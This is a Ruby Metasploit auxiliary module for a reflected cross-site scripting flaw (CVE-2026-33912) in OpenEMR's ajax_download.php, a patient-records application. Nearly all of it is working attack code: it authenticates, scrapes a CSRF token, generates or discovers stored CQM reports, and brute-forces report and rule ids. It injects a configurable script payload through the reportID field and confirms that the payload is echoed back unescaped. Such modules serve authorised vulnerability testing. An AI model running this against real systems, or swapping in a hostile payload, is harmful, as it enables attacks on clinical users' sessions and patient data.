class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  FALLBACK_RULES = %w[
    0421 0013 0028a 0028b 0041 0024 0038 0043 0018 0059 0061 0064 0002 0101 0384
  ].freeze

  REPORT_TYPES = %w[cqm_2014 cqm_2011].freeze

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.3 ajax_download.php Reflected XSS (reportID)',
        'Description' => %q{
          OpenEMR prior to 8.0.0.3 is vulnerable to reflected cross-site scripting
          in custom/ajax_download.php. The script reads $_POST['reportID'] without
          validation and echoes it back into the response as part of the generated
          zip filename ($zipFile), enabling reflected XSS. Reaching the raw echo
          requires an authenticated session, a valid csrf_token_form, and a
          reportID that resolves to a stored CQM report: the marker is appended to
          a numeric report id ("12<marker>") and MySQL numeric coercion performs
          the lookup, while the full string is echoed back unescaped. The issue was
          patched in 8.0.0.3 (commits 24dd47c, ae2a9e5) which cast/validate
          reportID as an integer. This module authenticates to OpenEMR, obtains a
          CSRF token, discovers (or generates) a stored CQM report id, submits a
          crafted reportID, and confirms the reflected payload is echoed unescaped.
        },
        'Author' => [
          'OpenEMR Security (GHSA-cpph-949w-w79v)',
          'AMENDER / Rezwanul Haque',
          'AMENDER'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-33912'],
          ['CWE', '79']
        ],
        'DisclosureDate' => 'Apr 15, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        Opt::RPORT(80),
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username', 'admin']),
        OptString.new('PASSWORD', [true, 'OpenEMR password', 'pass']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptString.new('TARGETFILE', [true, 'The reflected XSS payload to inject via reportID', 'AMNDRX912<svg/onload=1>']),
        OptString.new('RULEID', [true, 'The clinical rule ID used to trigger a report with patients', '1'])
      ]
    )
  end

  def confirm_pattern
    'AMNDRX912'
  end

  def fail_markers
    ['csrfNotVerified', 'login_screen.php', 'Site ID is missing', 'session timeout']
  end

  def session_lost?(body)
    body.to_s.include?('top.timed_out = true') && body.to_s.include?('login_screen.php')
  end

  # Two-phase OpenEMR login, relying on the HttpClient cookie jar
  # (keep_cookies => true) to persist the PHP session across requests,
  # exactly like a requests.Session in the reference PoC.
  def do_login
    # Phase 0: GET the login screen to seed the PHP session cookie.
    send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login', 'login_screen.php'),
      'keep_cookies' => true,
      'vars_get' => { 'site' => datastore['SITE'] }
    )

    # Phase 1: POST the login credentials.
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'keep_cookies' => true,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => datastore['SITE'],
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )

    return false unless res

    location = res.headers['Location'].to_s
    body = res.body.to_s

    if location.include?('login_screen.php') || body.include?('login_screen.php') ||
       location.include?('error=1') || body.include?('error=1')
      return false
    end

    # Phase 2 (OpenEMR 7.0.3+): finalize the session by following the
    # token_main redirect (if present).
    if location.include?('token_main') || location =~ %r{main\.php}i
      finalize_uri = location
      if finalize_uri =~ %r{^https?://}i
        begin
          finalize_uri = URI(finalize_uri).request_uri
        rescue StandardError
          # fall through, use as-is
        end
      end

      send_request_cgi(
        'method' => 'GET',
        'uri' => finalize_uri,
        'keep_cookies' => true
      )
    end

    true
  end

  # Fetch a csrf_token_form using the authenticated session cookie jar.
  def fetch_csrf_token
    sources = [
      [normalize_uri(target_uri.path, 'interface', 'reports', 'cqm.php'), { 'type' => 'cqm', 'site' => datastore['SITE'] }],
      [normalize_uri(target_uri.path, 'interface', 'reports', 'report_results.php'), { 'site' => datastore['SITE'] }],
      [normalize_uri(target_uri.path, 'interface', 'main', 'finder', 'dynamic_finder.php'), { 'site' => datastore['SITE'] }],
      [normalize_uri(target_uri.path, 'interface', 'main', 'tabs', 'main.php'), { 'site' => datastore['SITE'] }],
      [normalize_uri(target_uri.path, 'interface', 'reports', 'custom_report.php'), { 'site' => datastore['SITE'] }],
      [normalize_uri(target_uri.path, 'custom', 'ajax_download.php'), { 'site' => datastore['SITE'] }]
    ]

    sources.each do |uri, vars_get|
      res = send_request_cgi(
        'method' => 'GET',
        'uri' => uri,
        'keep_cookies' => true,
        'vars_get' => vars_get
      )
      next unless res

      token = extract_csrf(res)
      return token if token
    end

    nil
  end

  def extract_csrf(res)
    return nil unless res

    body = res.body.to_s

    if body =~ /name=["']csrf_token_form["'][^>]*value=["']([^"']+)["']/
      return Regexp.last_match(1)
    end
    if body =~ /value=["']([^"']+)["'][^>]*name=["']csrf_token_form["']/
      return Regexp.last_match(1)
    end
    if body =~ /csrf_token_form["']?\s*[:=]\s*["']([^"']+)["']/
      return Regexp.last_match(1)
    end
    if body =~ /csrf_token_js\s*=\s*["']([^"']+)["']/
      return Regexp.last_match(1)
    end

    nil
  end

  # Discover ids of already-stored CQM reports from the report results page.
  def discover_report_ids
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'reports', 'report_results.php'),
      'keep_cookies' => true,
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    return [] unless res

    res.body.to_s.scan(/report_id=(\d+)/).flatten.uniq.first(10)
  end

  # Generate and store a CQM report the way the report page does; return its
  # numeric id, or nil on failure.
  def create_report(csrf, report_type)
    res = send_request_cgi(
      {
        'method' => 'GET',
        'uri' => normalize_uri(target_uri.path, 'library', 'ajax', 'collect_new_report_id.php'),
        'keep_cookies' => true,
        'vars_get' => { 'csrf_token_form' => csrf, 'site' => datastore['SITE'] }
      }, 60
    )
    return nil unless res && res.code == 200

    m = res.body.to_s.match(/\A\s*(\d+)\s*\z/)
    return nil unless m

    report_id = m[1]
    now = Time.now
    begin_date = now - (365 * 24 * 60 * 60)

    res = send_request_cgi(
      {
        'method' => 'POST',
        'uri' => normalize_uri(target_uri.path, 'library', 'ajax', 'execute_cdr_report.php'),
        'keep_cookies' => true,
        'vars_get' => { 'site' => datastore['SITE'] },
        'vars_post' => {
          'csrf_token_form' => csrf,
          'provider' => '',
          'type' => report_type,
          'date_begin' => begin_date.strftime('%Y-%m-%d %H:%M:%S'),
          'date_target' => now.strftime('%Y-%m-%d %H:%M:%S'),
          'plan' => '',
          'labs_manual' => '0',
          'pat_prov_rel' => 'primary',
          'execute_report_id' => report_id
        }
      }, 300
    )
    return nil unless res && res.code == 200 && !session_lost?(res.body)

    report_id
  end

  # Rule ids advertised on a report's cqm page, plus the configured RULEID and
  # a set of common CQM (NQF) fallback codes.
  def rule_ids_for(report_id)
    page_rules = []
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'reports', 'cqm.php'),
      'keep_cookies' => true,
      'vars_get' => { 'report_id' => report_id, 'site' => datastore['SITE'] }
    )
    page_rules = res.body.to_s.scan(/\b(0\d{3}[a-z]?)\b/).flatten.uniq if res

    ([datastore['RULEID']] + page_rules + FALLBACK_RULES).compact.uniq.first(40)
  end

  def attempt_probe(csrf, report_id, rule_id, probe)
    send_request_cgi(
      {
        'method' => 'POST',
        'uri' => normalize_uri(target_uri.path, 'custom', 'ajax_download.php'),
        'keep_cookies' => true,
        'headers' => { 'X-Requested-With' => 'XMLHttpRequest' },
        'vars_get' => { 'site' => datastore['SITE'] },
        'vars_post' => {
          'csrf_token_form' => csrf,
          'reportID' => "#{report_id}#{probe}",
          'ruleID' => rule_id,
          'counter' => '1',
          'provider_id' => ''
        }
      }, 60
    )
  end

  def report_success(snippet)
    print_good("Reflected XSS confirmed - payload echoed unescaped: #{snippet}")
    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      name: 'OpenEMR ajax_download.php Reflected XSS (CVE-2026-33912)',
      refs: references,
      info: "Reflected marker #{confirm_pattern} echoed via reportID"
    )
  end

  def run
    unless do_login
      print_error('Authentication failed (check USERNAME/PASSWORD/SITE)')
      return
    end
    print_good('Authenticated to OpenEMR')

    csrf = fetch_csrf_token
    if csrf.nil?
      print_error('Could not obtain csrf_token_form')
      return
    end
    print_status("Obtained CSRF token: #{csrf}")

    # The sink is only reached when reportID resolves to a stored CQM report,
    # so the numeric report id is a required prefix for the payload.
    report_ids = discover_report_ids
    if report_ids.empty?
      print_status('No stored reports found; generating CQM reports')
      REPORT_TYPES.each do |rt|
        rid = create_report(csrf, rt)
        report_ids << rid if rid
      end
    end
    if report_ids.empty?
      report_ids = %w[1 2 3 4 5]
      print_status("No report generated; trying ids #{report_ids.join(', ')}")
    else
      print_status("Using stored report ids: #{report_ids.join(', ')}")
    end

    payload = datastore['TARGETFILE']
    # The marker becomes part of a server-side file name where '/' is a path
    # separator, so also try a slash-free equivalent.
    markers = [payload, payload.tr('/', ' ')].uniq

    last_body = ''
    report_ids.each do |report_id|
      rule_ids_for(report_id).each do |rule_id|
        markers.each do |probe|
          res = attempt_probe(csrf, report_id, rule_id, probe)
          next unless res

          body = res.body.to_s
          last_body = body

          if session_lost?(body)
            print_error('Session was lost before the probe reached the endpoint')
            return
          end

          next unless body.include?(confirm_pattern)

          snippet = body[/.{0,40}#{Regexp.escape(confirm_pattern)}.{0,40}/m].to_s.strip
          report_success(snippet)
          return
        end
      end
    end

    hit = fail_markers.find { |m| last_body =~ /#{Regexp.escape(m)}/i }
    if hit
      print_error("Reflected payload not found; failure marker present: #{hit}")
    else
      print_error('Reflected payload not found in response (target may be patched)')
    end
  end
end
